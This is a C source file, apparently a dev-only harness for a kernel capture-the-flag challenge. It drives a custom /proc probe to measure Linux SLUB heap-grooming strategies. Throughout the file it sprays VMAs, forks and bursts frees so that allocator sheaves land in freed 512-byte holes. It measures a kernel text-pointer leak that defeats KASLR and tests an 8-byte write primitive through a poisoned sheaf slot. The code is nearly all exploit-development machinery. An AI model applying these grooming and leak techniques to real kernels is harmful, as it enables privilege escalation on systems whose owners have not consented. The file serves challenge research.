/*
 * sheaftest.c - DEV-ONLY, never shipped.
 *
 * Drives build/sheafprobe/sheafprobe.c as uid 1000 under the challenge's seccomp
 * filter. Measures, for the scalar-only result path:
 *   - how often a SLUB sheaf lands in a freed 512-byte request block, and which
 *     pressure (allowlisted syscalls only) brings one in;
 *   - how often word +8 of that sheaf is a kernel *text* pointer, i.e. the
 *     rcu_head.func of a sheaf queued for its RCU free -> the KASLR leak;
 *   - whether the challenge's single 8-byte write into objects[i] gets that
 *     pointer handed out as a maple node -> the write primitive.
 *
 * usage: sheaftest <strategy> [n] [trials]
 *   strategies: none | churn | split | burst
 *
 * `burst` is the sharp one: a sheaf only lands in the hole if the allocator has
 * to *allocate* a fresh one, which it does only when the node barn has no empty
 * sheaf to recycle. Pure free pressure drains the barn (every kfree_rcu batch
 * that fills consumes an empty sheaf and hands back a full one), so: grow a big
 * VMA tree in a child FIRST, make the hole, then kill the child - exit_mmap()
 * frees the whole tree in one burst of kfree_rcu()s with no allocations mixed in.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <signal.h>
#include <sys/wait.h>
#include <sys/mman.h>
#include <sys/prctl.h>

#define PROBE  "/proc/sheafprobe"
#define HOLE   512

static int pfd;

static void cmd(const char *s)
{
	if (write(pfd, s, strlen(s)) < 0) {
		perror("write probe");
		_exit(1);
	}
}

static const char *rpt(char *buf, size_t n)
{
	ssize_t r;

	lseek(pfd, 0, SEEK_SET);
	r = read(pfd, buf, n - 1);
	if (r <= 0)
		return "readfail";
	buf[r] = 0;
	return buf;
}

static const char *verdict(char *buf, size_t n)   /* first line only */
{
	char *nl;
	const char *s = rpt(buf, n);

	nl = strchr((char *)s, '\n');
	if (nl)
		*nl = 0;
	return s;
}

static int has(const char *s, const char *k) { return strstr(s, k) != NULL; }

/* ---- pressure: allowlisted syscalls only ---- */

static void p_churn(int n)
{
	for (int i = 0; i < n; i++) {
		void *p = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
			       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
		if (p == MAP_FAILED)
			break;
		munmap(p, 4096);
	}
}

static void p_split(int n)
{
	size_t len = (size_t)n * 2 * 4096;
	unsigned char *p = mmap(NULL, len, PROT_READ | PROT_WRITE,
				MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

	if (p == MAP_FAILED)
		return;
	for (int i = 0; i < n; i++)
		mprotect(p + (size_t)i * 2 * 4096, 4096, PROT_READ);
	for (int i = 0; i < n; i++)
		mprotect(p + (size_t)i * 2 * 4096, 4096, PROT_READ | PROT_WRITE);
	munmap(p, len);
}

/*
 * Fork a child that builds an n-leaf VMA tree and then parks. The parent keeps
 * the pipe's write end open, so the child's read() blocks until we kill it:
 * the whole tree is still standing when the hole is made, and comes down in one
 * burst afterwards.
 */
static int grow_pipe[2];

static pid_t grow_child(int n)
{
	pid_t p;

	if (pipe(grow_pipe) < 0)
		return -1;
	p = fork();
	if (p < 0)
		return -1;
	if (p == 0) {
		char c;

		close(grow_pipe[1]);
		prctl(PR_SET_PDEATHSIG, SIGKILL);
		for (int i = 0; i < n; i++) {
			/* PROT_NONE every other page so nothing merges */
			void *q = mmap(NULL, 2 * 4096, PROT_READ | PROT_WRITE,
				       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
			if (q == MAP_FAILED)
				break;
			mprotect(q, 4096, PROT_NONE);
		}
		read(grow_pipe[0], &c, 1);    /* park until killed */
		_exit(0);
	}
	close(grow_pipe[0]);
	return p;
}

static void reap_child(pid_t p)
{
	kill(p, SIGKILL);
	wait4(p, NULL, 0, NULL);
	close(grow_pipe[1]);
}

/* ---- the measurement ---- */

/*
 * Build n VMAs in *this* process, once, up front. fork() then has to allocate
 * one vm_area_struct per VMA in dup_mmap() - a burst of allocations with no
 * frees mixed in, which drains the vm_area_struct barn and forces fresh
 * 512-byte sheaf allocations for *that* cache rather than maple_node's.
 */
/*
 * Ring-buffered VMA arena: keep at most ARENA_CAP live 2-page mappings
 * (~2*ARENA_CAP VMAs, well under max_map_count=65530). Allocating a new one
 * recycles the oldest, so sustained calls give continuous alloc+free churn of
 * vm_area_struct / maple_node without ever hitting the map-count ceiling - the
 * prerequisite for running hundreds of retry attempts in one boot.
 */
#define ARENA_CAP 12000
static void *arena[ARENA_CAP];
static int arena_head, arena_full;

static void grow_self(int n)
{
	for (int i = 0; i < n; i++) {
		void *q = mmap(NULL, 2 * 4096, PROT_READ | PROT_WRITE,
			       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
		if (q == MAP_FAILED)
			break;
		mprotect(q, 4096, PROT_NONE);
		if (arena_full && arena[arena_head])
			munmap(arena[arena_head], 2 * 4096);
		arena[arena_head] = q;
		if (++arena_head == ARENA_CAP) {
			arena_head = 0;
			arena_full = 1;
		}
	}
}

/* monotonic drain inside a throwaway child: no recycling, freed on exit */
static void grow_monotonic(int n)
{
	for (int i = 0; i < n; i++) {
		void *q = mmap(NULL, 2 * 4096, PROT_READ | PROT_WRITE,
			       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
		if (q == MAP_FAILED)
			break;
		mprotect(q, 4096, PROT_NONE);
	}
}

/*
 * multi-hole + oracle: the realistic exploit model. Open N dangling holes, then
 * do ONE monotonic barn-drain in a fresh child; the drain's alloc_empty_sheaf
 * kmallocs land sheaves in SOME of the N holes. Scan picks the winners. A single
 * watched hole is ~1%, but a drain fires dozens of sheaf allocs - so the
 * question is how many of N holes catch one.
 */
static void run_multi(int holes, int drain, int trials)
{
	char buf[4096], hc[32];
	int landed_trials = 0, total_sheaves = 0, best = 0;

	snprintf(hc, sizeof(hc), "holes %d", holes);
	printf("SHEAFMULTI holes=%d drain=%d trials=%d uid=%d\n",
	       holes, drain, trials, (int)getuid());
	for (int t = 0; t < trials; t++) {
		int pf[2];
		pid_t c;
		char x = 0;
		const char *v;

		cmd(hc);                       /* N dangling holes on the freelist */
		if (pipe(pf) < 0)
			break;
		c = fork();
		if (c == 0) {
			close(pf[0]);
			prctl(PR_SET_PDEATHSIG, SIGKILL);
			grow_monotonic(drain);     /* drain the barn */
			if (write(pf[1], "x", 1) < 0)
				_exit(1);
			for (;;) pause();          /* keep the tree standing */
		}
		close(pf[1]);
		if (read(pf[0], &x, 1) != 1) { /* wait until drained */ }
		close(pf[0]);
		cmd("scan");
		v = verdict(buf, sizeof(buf));
		printf("  t%-2d %s\n", t, v);
		{
			const char *p = strstr(v, "sheaves=");
			int s = p ? atoi(p + 8) : 0;

			if (s > 0) landed_trials++;
			total_sheaves += s;
			if (s > best) best = s;
		}
		kill(c, SIGKILL);
		wait4(c, NULL, 0, NULL);
	}
	printf("SHEAFMULTI-SUMMARY holes=%d drain=%d trials=%d landed_trials=%d/%d total_sheaves=%d best=%d\n",
	       holes, drain, trials, landed_trials, trials, total_sheaves, best);
	puts("SHEAFTEST-DONE");
}

static void p_forkbig(void)
{
	pid_t p = fork();

	if (p == 0)
		_exit(0);
	if (p > 0)
		wait4(p, NULL, 0, NULL);
}

struct run {
	const char *strategy;
	int n;
	pid_t child;
	int grown;
};

static void pre(struct run *r)
{
	r->child = -1;
	if (!strcmp(r->strategy, "burst"))
		r->child = grow_child(r->n);
	if (!strcmp(r->strategy, "forkbig") && !r->grown) {
		grow_self(r->n);
		r->grown = 1;
	}
	/*
	 * grow: the one strategy that drives alloc_empty_sheaf(maple_node).
	 * Once, up front, grow a large VMA tree to drain the maple_node barn of
	 * cached sheaves (sustained allocation forces refills; past ~20 cached
	 * sheaves every further refill must alloc_empty_sheaf -> kmalloc the
	 * sheaf struct). After that the barn stays empty, so each incremental
	 * grow in post() - run *after* the hole is freed - kmallocs a fresh
	 * maple_node sheaf (288B -> kmalloc-512) straight into our hole.
	 */
	if (!strcmp(r->strategy, "grow") && !r->grown) {
		grow_self(r->n * 4);
		r->grown = 1;
	}
}

static void post(struct run *r)
{
	if (!strcmp(r->strategy, "churn"))
		p_churn(r->n);
	else if (!strcmp(r->strategy, "split"))
		p_split(r->n);
	else if (!strcmp(r->strategy, "forkbig"))
		p_forkbig();
	else if (!strcmp(r->strategy, "burst") && r->child > 0)
		reap_child(r->child);
	else if (!strcmp(r->strategy, "grow"))
		grow_self(r->n);   /* sustained maple alloc AFTER the hole is freed */
}

int main(int argc, char **argv)
{
	struct run r = { .strategy = (argc > 1) ? argv[1] : "burst",
			 .n = (argc > 2) ? atoi(argv[2]) : 2000 };
	int trials = (argc > 3) ? atoi(argv[3]) : 12;
	char buf[4096], hc[32];
	int sheaf = 0, text = 0, untouched = 0, other = 0, shown = 0;
	int consumed = 0, poked = 0;

	pfd = open(PROBE, O_RDWR);
	if (pfd < 0) {
		perror("open " PROBE);
		return 1;
	}
	if (!strcmp(r.strategy, "multi")) {
		/* args: multi <holes> <trials> ; n doubles as drain size via env-free default */
		int holes = (argc > 2) ? atoi(argv[2]) : 512;
		int drain = (argc > 4) ? atoi(argv[4]) : 30000;

		run_multi(holes, drain, trials);
		close(pfd);
		return 0;
	}
	snprintf(hc, sizeof(hc), "hole %d", HOLE);
	printf("SHEAFTEST strategy=%s n=%d trials=%d hole=%d uid=%d\n",
	       r.strategy, r.n, trials, HOLE, (int)getuid());

	for (int t = 0; t < trials; t++) {
		const char *v;

		pre(&r);
		cmd(hc);                       /* hole first, pressure after */
		post(&r);
		cmd("peek");
		v = verdict(buf, sizeof(buf));
		if (has(v, "V=sheaf")) {
			sheaf++;
			if (has(v, "t8=1"))
				text++;
			if (!shown) {
				printf("--- first landing ---\n%s",
				       rpt(buf, sizeof(buf)));
				shown = 1;
			}
		} else if (has(v, "V=untouched"))
			untouched++;
		else
			other++;
		printf("  t%-2d %s\n", t, v);

		/*
		 * Write primitive: poison objects[1] - the lowest index a stale
		 * slot can reach, and the one a refill cannot overwrite (refill
		 * only writes entries at/above `size`). Then keep the tree
		 * churning so the sheaf drains down to it.
		 */
		if (has(v, "V=sheaf")) {
			cmd("poke 1");
			printf("     poke: %s\n", verdict(buf, sizeof(buf)));
			poked++;
			p_split(256);
			p_churn(512);
			cmd("check");
			v = verdict(buf, sizeof(buf));
			printf("     check: %s\n", v);
			if (has(v, "CONSUMED"))
				consumed++;
		}
	}
	printf("SUMMARY strategy=%s n=%d sheaf=%d/%d text@8=%d untouched=%d other=%d consumed=%d/%d\n",
	       r.strategy, r.n, sheaf, trials, text, untouched, other, consumed, poked);
	close(pfd);
	puts("SHEAFTEST-DONE");
	return 0;
}
